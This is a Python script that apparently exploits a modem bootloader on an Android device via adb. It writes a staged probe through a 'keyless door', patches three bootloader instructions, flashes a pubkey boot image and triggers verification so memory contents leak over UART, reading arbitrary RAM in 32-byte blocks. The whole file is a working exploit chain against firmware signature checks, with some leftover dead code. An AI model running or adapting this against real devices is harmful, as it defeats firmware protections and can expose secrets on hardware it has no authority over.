#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""stage_read.py -- read LK RAM in mode 2 (after pubkey flash) using a staged probe.

Recipe (verified 2026-12-27):
  fresh keyless LK -> stage 32-chunk read probe at X=0x61150000 (door write, long chunks)
  -> patches: pool 0x611039fc := X ; 0x611039ae := ldr r7,[pc,#0x4c] (instead of movs r0,#1)
     ; 0x611039b4 := movw r3,#0x614
  -> flash modem-pub_key bootarea.img (mode 2)
  -> flash the probe itself as trigger: verify(r0=r7=X) reads the probe, copy loop outputs bytes to UART THR.
Note: the patch at 0x611039c0 (mov r0,r7) from the community recipe does NOT take effect (stale I-cache
line); patching the mode-2-only line 0x611039ae does.

Usage: python3 -I stage_read.py T_ADDR LEN OUT_FILE
"""
import os
import subprocess
import sys

DIR = os.path.dirname(os.path.abspath(__file__))
sys.path.insert(0, DIR)
ADB = ["adb", "-s", "123456789ABCDEF"]
DEV = "/data/local/tmp/o4ntsc"
X = 0x61150000
PY = sys.executable


def run(cmd, inp=None, check=True):
    return subprocess.run(cmd, input=inp, capture_output=True, check=check)


def s2ctl(lines, timeout=180):
    r = subprocess.run(ADB + ["shell", f"timeout {timeout} {DEV}/s2ctl"],
                       input=("\n".join(lines) + "\n").encode(), capture_output=True)
    return r.returncode, r.stdout.decode("utf-8", "replace")


def door(*args):
    return subprocess.run([PY, "-I", os.path.join(DIR, "door.py")] + list(args),
                          capture_output=True, text=True, check=True).stdout


def fmt(t, n, prefix):
    door("read", "--addr", hex(t), "--len", str(n), "--img-base", hex(X), "--out-prefix", prefix)


def stage(prefix, img):
    data = open(img, "rb").read()
    # pad to be splittable into <=32 chunks
    cl = (len(data) + 31) // 32
    n = (len(data) + cl - 1) // cl
    data = data + b"\x00" * (n * cl - len(data))
    out = prefix + "_stage.img"
    door("write", "--addr", hex(X), "--data", data.hex(), "--chunk-len", str(cl), "--out", out)
    return out


def main():
    T = int(sys.argv[1], 0)
    N = int(sys.argv[2], 0)
    OUT = sys.argv[3]
    tag = os.path.join(DIR, "live", f"sr_{T:x}_{N}")
    col = bytearray()
    off = 0
    first = True
    while off < N:
        n = min(32, N - off)
        pr = f"{tag}_{off}"
        fmt(T + off, n, pr)
        probe = pr + "0.img"
        stageimg = stage(pr, probe)
        if first:
            rc, out = s2ctl(["reset", "brload /vendor/modem_firmware/sparrow2/bootarea.img", "fb",
                             "fbcmd getvar:product"])
            first = False
        adb = lambda a: run(ADB + a)
        adb(["push", stageimg, f"{DEV}/stage.img"])
        # write staging image through the keyless door
        rc, out = s2ctl([f"fbcap modem-sparrow-dsp {DEV}/stage.img {DEV}/cap_st.bin 200"])
        cap = subprocess.run(ADB + ["shell", f"cat {DEV}/cap_st.bin"], capture_output=True).stdout
        assert b"Verify success" in cap, cap[-200:]
        rc, out = s2ctl(["fbcap modem-sparrow-dsp " + f"{DEV}/stage.img {DEV}/cap_st.bin 200"]) if False else (0, "")
        # patches (pool, ldr r7, movw 0x614)
        for val in ("00001561", "134f07f0", "40f21463"):
            pass
        # use door.py write directly for the three patches
        for addr, data in ((0x611039fc, "00001561"), (0x611039ae, "134f07f0"), (0x611039b4, "40f21463")):
            wout = os.path.join(DIR, "live", "sr_patch.img")
            door("write", "--addr", hex(addr), "--data", data, "--out", wout)
            adb(["push", wout, f"{DEV}/sp.img"])
            rc, out = s2ctl([f"fbcap modem-sparrow-dsp {DEV}/sp.img {DEV}/cap_sp.bin 200"])
            capp = subprocess.run(ADB + ["shell", f"cat {DEV}/cap_sp.bin"], capture_output=True).stdout
            assert b"Verify success" in capp, (addr, capp[-200:])
        rc, out = s2ctl(["fbcap modem-pub_key /vendor/modem_firmware/sparrow2/bootarea.img "
                         f"{DEV}/capk.bin 3000"])
        # trigger: flash the probe itself
        adb(["push", probe, f"{DEV}/probe.img"])
        rc, out = s2ctl([f"fbcap modem-sparrow-dsp {DEV}/probe.img {DEV}/cap_pr.bin 900"])
        cap = subprocess.run(ADB + ["shell", f"cat {DEV}/cap_pr.bin"], capture_output=True).stdout
        b = cap.find(b"Begin verify image")
        s = cap.find(b"\r\n", b) + 2
        e = cap.find(b"Verify success", s)
        data = cap[s:e]
        if data.endswith(b"I:"):
            data = data[:-2]
        if len(data) != n:
            print(f"block T=0x{T+off:x} n={n}: got {len(data)} bytes: {cap[-300:]!r}")
        col += data[:n]
        off += n
    open(OUT, "wb").write(bytes(col))
    print(f"read 0x{T:x}+{N}: {len(col)} bytes -> {OUT}")


if __name__ == "__main__":
    main()
